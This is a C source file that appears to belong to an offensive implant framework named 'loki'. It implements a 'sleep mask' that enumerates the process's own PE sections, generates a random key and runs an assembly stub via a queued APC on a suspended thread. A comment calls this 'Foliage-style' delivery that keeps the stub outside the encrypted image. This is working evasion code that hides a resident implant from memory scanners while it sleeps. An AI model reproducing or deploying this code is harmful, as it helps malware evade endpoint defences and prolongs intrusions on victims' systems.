#include "loki/sleep_mask.h"

#include <windows.h>
#include <bcrypt.h>

#include <stdint.h>
#include <string.h>

#define LOKI_SLEEP_MAX_SECTIONS 16U
#define LOKI_SLEEP_KEY_SIZE 32U

extern uint8_t loki_sleep_stub_start[];
extern uint8_t loki_sleep_stub_end[];

typedef struct loki_sleep_section {
    void *base;
    uint64_t size;
    uint32_t protect;
    uint32_t reserved;
} loki_sleep_section;

typedef struct loki_sleep_context {
    void *virtual_protect;
    void *sleep_fn;
    uint32_t sleep_ms;
    uint32_t section_count;
    uint32_t old_protect;
    volatile uint32_t completed;
    loki_sleep_section sections[LOKI_SLEEP_MAX_SECTIONS];
    uint8_t key[LOKI_SLEEP_KEY_SIZE];
    HANDLE completion_event;
} loki_sleep_context;

static bool store_procedure(void *field, HMODULE module, const char *name)
{
    FARPROC procedure = GetProcAddress(module, name);
    if (procedure == NULL || sizeof(procedure) != sizeof(void *)) {
        return false;
    }
    memcpy(field, &procedure, sizeof(procedure));
    return true;
}

static bool add_section(loki_sleep_context *context,
                        void *base,
                        uint64_t size,
                        uint32_t protect)
{
    loki_sleep_section *section;
    if (context == NULL || base == NULL || size == 0U ||
        context->section_count >= LOKI_SLEEP_MAX_SECTIONS) {
        return false;
    }
    section = &context->sections[context->section_count++];
    section->base = base;
    section->size = size;
    section->protect = protect;
    section->reserved = 0U;
    return true;
}

static bool build_sections(loki_sleep_context *context)
{
    uint8_t *image = (uint8_t *)GetModuleHandleW(NULL);
    IMAGE_DOS_HEADER *dos;
    IMAGE_NT_HEADERS64 *nt;
    IMAGE_SECTION_HEADER *section;
    uint32_t index;

    if (image == NULL || context == NULL) {
        return false;
    }
    dos = (IMAGE_DOS_HEADER *)image;
    if (dos->e_magic != IMAGE_DOS_SIGNATURE) {
        return false;
    }
    nt = (IMAGE_NT_HEADERS64 *)(image + dos->e_lfanew);
    if (nt->Signature != IMAGE_NT_SIGNATURE ||
        nt->OptionalHeader.Magic != IMAGE_NT_OPTIONAL_HDR64_MAGIC ||
        nt->OptionalHeader.SizeOfImage == 0U ||
        nt->OptionalHeader.SizeOfHeaders == 0U ||
        nt->FileHeader.NumberOfSections == 0U) {
        return false;
    }
    if (!add_section(context, image, nt->OptionalHeader.SizeOfHeaders,
                     PAGE_READONLY)) {
        return false;
    }
    section = IMAGE_FIRST_SECTION(nt);
    for (index = 0U; index < nt->FileHeader.NumberOfSections; ++index) {
        DWORD size = section[index].Misc.VirtualSize;
        DWORD offset = section[index].VirtualAddress;
        DWORD characteristics = section[index].Characteristics;
        DWORD protect;

        if (size == 0U) {
            size = section[index].SizeOfRawData;
        }
        if (size == 0U ||
            (characteristics & (DWORD)IMAGE_SCN_MEM_DISCARDABLE) != 0U) {
            continue;
        }
        if (offset < nt->OptionalHeader.SizeOfHeaders ||
            (uint64_t)offset + (uint64_t)size >
                (uint64_t)nt->OptionalHeader.SizeOfImage) {
            return false;
        }
        if ((characteristics & (DWORD)IMAGE_SCN_MEM_EXECUTE) != 0U) {
            if ((characteristics & (DWORD)IMAGE_SCN_MEM_WRITE) != 0U) {
                return false;
            }
            protect = PAGE_EXECUTE_READ;
        } else if ((characteristics & (DWORD)IMAGE_SCN_MEM_WRITE) != 0U) {
            protect = PAGE_READWRITE;
        } else {
            protect = PAGE_READONLY;
        }
        if (!add_section(context, image + offset, size, protect)) {
            return false;
        }
    }
    return context->section_count > 0U;
}

bool loki_sleep_mask_init(loki_sleep_mask *mask)
{
    loki_sleep_context *context;
    HMODULE kernel32;
    size_t stub_size;
    DWORD old_protect = 0U;

    if (mask == NULL) {
        return false;
    }
    ZeroMemory(mask, sizeof(*mask));
    kernel32 = GetModuleHandleW(L"kernel32.dll");
    if (kernel32 == NULL) {
        return false;
    }
    context = (loki_sleep_context *)VirtualAlloc(
        NULL, sizeof(*context), MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (context == NULL) {
        return false;
    }
    ZeroMemory(context, sizeof(*context));
    if (!store_procedure(&context->virtual_protect, kernel32, "VirtualProtect") ||
        !store_procedure(&context->sleep_fn, kernel32, "Sleep") ||
        !build_sections(context)) {
        VirtualFree(context, 0U, MEM_RELEASE);
        return false;
    }
    stub_size = (size_t)(loki_sleep_stub_end - loki_sleep_stub_start);
    if (stub_size == 0U) {
        VirtualFree(context, 0U, MEM_RELEASE);
        return false;
    }
    mask->stub = VirtualAlloc(NULL, stub_size, MEM_COMMIT | MEM_RESERVE,
                              PAGE_READWRITE);
    if (mask->stub == NULL) {
        VirtualFree(context, 0U, MEM_RELEASE);
        return false;
    }
    memcpy(mask->stub, loki_sleep_stub_start, stub_size);
    if (VirtualProtect(mask->stub, stub_size, PAGE_EXECUTE_READ,
                       &old_protect) == FALSE ||
        FlushInstructionCache(GetCurrentProcess(), mask->stub, stub_size) == FALSE) {
        VirtualFree(mask->stub, 0U, MEM_RELEASE);
        VirtualFree(context, 0U, MEM_RELEASE);
        ZeroMemory(mask, sizeof(*mask));
        return false;
    }
    mask->context = context;
    mask->stub_size = stub_size;
    mask->ready = true;
    return true;
}

void loki_sleep_mask_destroy(loki_sleep_mask *mask)
{
    if (mask == NULL) {
        return;
    }
    if (mask->stub != NULL) {
        VirtualFree(mask->stub, 0U, MEM_RELEASE);
    }
    if (mask->context != NULL) {
        SecureZeroMemory(mask->context, sizeof(loki_sleep_context));
        VirtualFree(mask->context, 0U, MEM_RELEASE);
    }
    ZeroMemory(mask, sizeof(*mask));
}

static DWORD WINAPI sleep_worker(LPVOID parameter)
{
    loki_sleep_context *context = (loki_sleep_context *)parameter;

    /* Foliage-style APC delivery: the worker is suspended, APCs are queued,
     * then it resumes into an alertable wait. The APC executes the sleep
     * stub outside the encrypted image sections. */
    while (context->completed == 0U) {
        DWORD result = SleepEx(INFINITE, TRUE);
        if (result == WAIT_FAILED) {
            break;
        }
    }
    if (context->completion_event != NULL) {
        (void)SetEvent(context->completion_event);
    }
    return 0U;
}

void loki_sleep_masked(loki_sleep_mask *mask, DWORD milliseconds)
{
    loki_sleep_context *context;
    typedef void (*sleep_stub_function)(void *);
    sleep_stub_function stub = NULL;
    PAPCFUNC apc = NULL;
    HANDLE event = NULL;
    HANDLE thread = NULL;
    bool apc_started = false;

    if (mask == NULL || !mask->ready || mask->context == NULL ||
        mask->stub == NULL || sizeof(stub) != sizeof(mask->stub)) {
        Sleep(milliseconds);
        return;
    }
    context = (loki_sleep_context *)mask->context;
    if (BCryptGenRandom(NULL, context->key, LOKI_SLEEP_KEY_SIZE,
                        BCRYPT_USE_SYSTEM_PREFERRED_RNG) < 0) {
        Sleep(milliseconds);
        return;
    }
    context->sleep_ms = milliseconds == 0U ? 1U : (uint32_t)milliseconds;
    context->completed = 0U;
    event = CreateEventW(NULL, FALSE, FALSE, NULL);
    if (event != NULL) {
        context->completion_event = event;
        thread = CreateThread(NULL, 0U, sleep_worker, context,
                              CREATE_SUSPENDED, NULL);
        memcpy(&apc, &mask->stub, sizeof(apc));
        if (thread != NULL &&
            QueueUserAPC(apc, thread,
                         (ULONG_PTR)context) != 0U &&
            ResumeThread(thread) != (DWORD)-1) {
            apc_started = true;
        } else {
            if (thread != NULL) {
                (void)TerminateThread(thread, 0U);
                CloseHandle(thread);
                thread = NULL;
            }
        }
    }
    if (apc_started) {
        (void)WaitForSingleObject(event, INFINITE);
        (void)WaitForSingleObject(thread, INFINITE);
        CloseHandle(thread);
        CloseHandle(event);
    } else {
        if (thread != NULL) {
            CloseHandle(thread);
        }
        if (event != NULL) {
            CloseHandle(event);
        }
        memcpy(&stub, &mask->stub, sizeof(stub));
        stub(context);
    }
    context->completion_event = NULL;
    SecureZeroMemory(context->key, sizeof(context->key));
}